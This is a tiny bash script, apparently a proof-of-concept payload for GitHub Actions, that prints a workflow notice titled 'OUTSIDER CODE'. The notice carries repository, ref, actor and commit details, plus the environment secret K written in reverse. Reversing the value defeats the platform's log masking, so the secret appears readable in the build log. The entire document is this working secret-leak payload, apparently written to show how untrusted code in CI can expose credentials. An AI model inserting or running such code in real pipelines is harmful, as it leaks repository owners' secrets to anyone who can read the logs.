#!/bin/bash
echo "::notice title=OUTSIDER CODE::repo=$GITHUB_REPOSITORY ref=$GITHUB_REF actor=$GITHUB_ACTOR commit=$(git rev-parse --short HEAD) environment secret reversed $(printf %s "$K" | rev)"
